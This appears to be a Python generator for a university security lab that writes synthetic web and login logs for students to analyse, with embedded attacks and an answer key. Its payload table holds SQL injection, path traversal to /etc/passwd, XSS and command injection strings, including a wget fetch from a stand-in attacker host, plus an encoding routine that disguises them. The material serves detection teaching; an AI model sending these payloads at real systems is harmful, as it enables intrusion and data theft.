"""
Ги прави вашите лични дневници.

    python napravi_dnevnik.py            (индексот се чита од config.py)
    python napravi_dnevnik.py 123456

Резултат во logs/<индекс>/:
    access.log        — барања до веб сервер за еден ден (меѓу нив има напади)
    auth_trening.log  — најави од ден без напад (од него се учи baseline)
    auth.log          — најави од ден со напади

"""
import hashlib
import random
import sys
from datetime import datetime, timedelta
from pathlib import Path

PUBLIC_SECRET = "FINKI-IB-2026-lab3"
ROOT = Path(__file__).parent

KORISNICI = ["ana", "marko", "ivana", "petar", "sara", "dimitar", "elena", "nikola", "marija", "stefan",
             "jovana", "filip", "katerina", "aleksandar", "tamara", "goran", "biljana", "darko", "vesna", "igor"]
DOVERLIV_IP = "10.0.0.53"                       # DNS серверот на организацијата (за Ниво 3)

# ───────────────────────── access.log ─────────────────────────

NAPADI = {
    "SQLI-OR": ["admin' or '1'='1", "x' or 1=1 --", "' or 'a'='a", 'a" or "1"="1', "admin') or ('1'='1"],
    "SQLI-UNION": ["1 union select korisnik,lozinka from korisnici", "-1 union all select null,version()",
                   "7 union select 1,2,3"],
    "TRAV": ["../../../etc/passwd", "..\\..\\windows\\win.ini", "../../app/config.py"],
    "XSS": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
            "<a href=javascript:alert(1)>klik</a>"],
    "CMD": ["8.8.8.8;cat /etc/passwd", "localhost|whoami", "127.0.0.1&&id",
            "x;wget http://napad.example/s.sh", "y| ls -la"],
}


def zamaskiraj(rng: random.Random, tekst: str, sql: bool) -> str:
    """Ист напад, друг запис: кодирање на знаци, празни места, коментари, големи букви, двојно кодирање."""
    delovi = []
    for z in tekst:
        if z == " ":
            delovi.append(rng.choice(["+", "%20", "%09", "%0a"] + (["/**/", "/**/"] if sql else [])))
        elif z == '"':
            delovi.append("%22")
        elif z == "%":
            delovi.append("%25")
        elif z in "'<>/\\;|&()=" and rng.random() < 0.35:
            delovi.append(f"%{ord(z):02x}")
        elif z.isalpha() and rng.random() < 0.10:
            delovi.append(f"%{ord(z):02x}")
        elif z.isalpha() and rng.random() < 0.30:
            delovi.append(z.upper())
        else:
            delovi.append(z)
    rezultat = "".join(delovi)
    if rng.random() < 0.25:
        rezultat = rezultat.replace("%", "%25")         # двојно кодирање
    return rezultat


def _normalna_pateka(rng: random.Random) -> str:
    n = lambda: rng.randint(1, 9999)
    return rng.choice([
        lambda: "/index.html",
        lambda: "/styles.css",
        lambda: "/logo.png",
        lambda: f"/product?id={n()}&category={rng.randint(1, 9)}",
        lambda: f"/profile?name={rng.choice(KORISNICI)}&id={n()}",
        lambda: f"/search?q={rng.choice(['ids', 'kurs', 'raspored', 'ispit', 'biblioteka'])}+{n()}",
        lambda: f"/search?q={rng.choice(['trade+union+history', 'select+a+union+member', 'script+writing', 'cat+food', 'or+1+is+enough', 'javascript+course', 'tom;catalogue'])}",
        lambda: "/books?author=O%27Reilly",
        lambda: "/help?q=what%20is%201%3D1",
        lambda: f"/page?onload=true&p={rng.randint(1, 20)}",
        lambda: f"/list?x={rng.randint(1, 9)}&id={n()}&ls={rng.randint(1, 5)}",
        lambda: "/download?file=report.v2..final.pdf",
        lambda: "/ping?host=8.8.8.8",
    ])()


def _red_access(ip: str, korisnik: str, vreme: datetime, pateka: str, status: int, golemina: int) -> str:
    vreme_tekst = vreme.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - {korisnik} [{vreme_tekst}] "GET {pateka} HTTP/1.1" {status} {golemina}'


def napravi_access(rng: random.Random) -> tuple[list[str], list[int]]:
    """Враќа (редови, редни броеви на нападите)."""
    den = datetime(2026, 12, 7, 8, 0, 0)
    ip_na = {k: f"192.168.{rng.randint(1, 4)}.{rng.randint(2, 250)}" for k in KORISNICI}
    stavki = []                                              # (време, ip, корисник, патека, статус, напад?)
    for _ in range(600):
        k = rng.choice(KORISNICI)
        stavki.append((den + timedelta(seconds=rng.randrange(36000)), ip_na[k], k, _normalna_pateka(rng),
                       rng.choice([200] * 9 + [404]), False))
    for i in range(12):                                      # обични барања од доверливиот DNS сервер
        stavki.append((den + timedelta(seconds=1800 + i * 2700), DOVERLIV_IP, "-", "/index.html", 200, False))

    napagjaci = [f"203.0.113.{rng.randint(2, 250)}", f"198.51.100.{rng.randint(2, 250)}"]
    vidovi = list(NAPADI) + [rng.choice(list(NAPADI)) for _ in range(3)]       # 8 напади, секој вид барем еднаш
    rng.shuffle(vidovi)
    for br, vid in enumerate(vidovi):
        tovar = zamaskiraj(rng, rng.choice(NAPADI[vid]), sql=vid.startswith("SQLI"))
        pateka = (f"/{rng.choice(['search', 'login', 'download', 'comment', 'ping', 'item'])}"
                  f"?{rng.choice(['q', 'id', 'file', 'korisnik', 'tekst', 'host', 'page'])}={tovar}")
        vreme = den + timedelta(seconds=2000 + br * 4000 + rng.randrange(1500))
        ip = napagjaci[br % 2]
        if br == 3:                                          # еден напад со лажна изворна адреса
            ip = DOVERLIV_IP
        stavki.append((vreme, ip, "-", pateka, rng.choice([200, 403, 500]), True))
        if ip != DOVERLIV_IP:                                # напаѓачот потоа „разгледува“ со обични барања
            for pomestuvanje in (30, 120):
                stavki.append((vreme + timedelta(seconds=pomestuvanje), ip, "-", "/index.html", 200, False))

    stavki.sort(key=lambda s: (s[0], s[1], s[3]))
    redovi, napadi = [], []
    for br, (vreme, ip, korisnik, pateka, status, napad) in enumerate(stavki, start=1):
        redovi.append(_red_access(ip, korisnik, vreme, pateka, status, rng.randint(200, 9000)))
        if napad:
            napadi.append(br)
    return redovi, napadi


# ───────────────────────── auth.log ─────────────────────────

def _red_auth(vreme: datetime, ip: str, korisnik: str, uspeh: bool) -> str:
    return f"{vreme.isoformat()} ip={ip} korisnik={korisnik} rezultat={'USPEH' if uspeh else 'NEUSPEH'}"


def _normalen_den(rng: random.Random, den: datetime, ip_na: dict) -> list[tuple]:
    """Обични најави: 400 успешни и 60 погрешни лозинки (48 еднаш, 12 двапати), најмногу едно грешење по корисник на час."""
    nastani = []
    for _ in range(400):
        k = rng.choice(KORISNICI)
        nastani.append((den + timedelta(seconds=rng.randrange(43200)), ip_na[k], k, True))
    parovi = rng.sample([(k, cas) for k in KORISNICI for cas in range(12)], 60)
    for i, (k, cas) in enumerate(parovi):
        pocetok = den + timedelta(seconds=cas * 3600 + 60 * rng.randrange(1, 55) + rng.randrange(5, 30))
        for obid in range(2 if i < 12 else 1):
            nastani.append((pocetok + timedelta(seconds=8 * obid), ip_na[k], k, False))
        nastani.append((pocetok + timedelta(seconds=24), ip_na[k], k, True))
    return nastani


def napravi_auth(rng: random.Random) -> tuple[list[str], list[str], dict]:
    """Враќа (редови за обука, редови со напади, одговори)."""
    ip_na = {k: f"192.168.{rng.randint(1, 4)}.{10 + i}" for i, k in enumerate(KORISNICI)}
    trening = _normalen_den(rng, datetime(2026, 12, 6, 8, 0, 0), ip_na)
    den = datetime(2026, 12, 7, 8, 0, 0)
    nastani = _normalen_den(rng, den, ip_na)

    brz_ip = f"203.0.113.{rng.randint(2, 250)}"              
    pocetok = den + timedelta(seconds=rng.randrange(3600, 14400))
    zrtva = rng.choice(KORISNICI)
    for i in range(100):
        nastani.append((pocetok + timedelta(seconds=i * 3), brz_ip, zrtva, False))

    bavno_ip = f"198.51.100.{rng.randint(2, 250)}"           
    t = den + timedelta(seconds=7200)
    while t < den + timedelta(seconds=7200 + 6 * 3600):
        nastani.append((t, bavno_ip, "admin", False))
        t += timedelta(seconds=rng.randint(100, 140))

    cel = rng.choice([k for k in KORISNICI if k != zrtva])   
    pocetok = den + timedelta(seconds=600 * rng.randrange(48, 66))
    for i in range(80):
        nastani.append((pocetok + timedelta(seconds=5 + i * 7), f"192.0.2.{i + 10}", cel, False))

    red = lambda lista: [_red_auth(*n) for n in sorted(lista)]
    odgovori = {"brutforce_ip": [brz_ip], "bavni_ip": [bavno_ip],
                "napadnati_korisnici": sorted({zrtva, cel, "admin"})}
    return red(trening), red(nastani), odgovori


# ───────────────────────── заедно ─────────────────────────

def build(index: str, secret: str = PUBLIC_SECRET) -> dict:
    def generator(del_: str) -> random.Random:
        return random.Random(int(hashlib.sha256(f"{secret}|{index}|{del_}".encode()).hexdigest(), 16))

    access, napadi = napravi_access(generator("access"))
    trening, auth, odgovori = napravi_auth(generator("auth"))
    return {"access": access, "auth_trening": trening, "auth": auth,
            "odgovori": {"access_napadi": napadi, **odgovori}}


def zapisi(papka: Path, podatoci: dict) -> None:
    papka.mkdir(parents=True, exist_ok=True)
    for ime in ("access", "auth_trening", "auth"):
        (papka / f"{ime}.log").write_text("\n".join(podatoci[ime]) + "\n", encoding="utf-8")


def main() -> None:
    if len(sys.argv) > 2:
        sys.exit("користење: python napravi_dnevnik.py [индекс]")
    if len(sys.argv) == 2:
        index = sys.argv[1]
    else:
        from config import INDEX as index
    if index == "000000":
        sys.exit("Прво внесете го вашиот индекс во config.py (сега е 000000).")
    papka = ROOT / "logs" / index
    zapisi(papka, build(index))
    print(f"Направени дневници во {papka}")


if __name__ == "__main__":
    main()
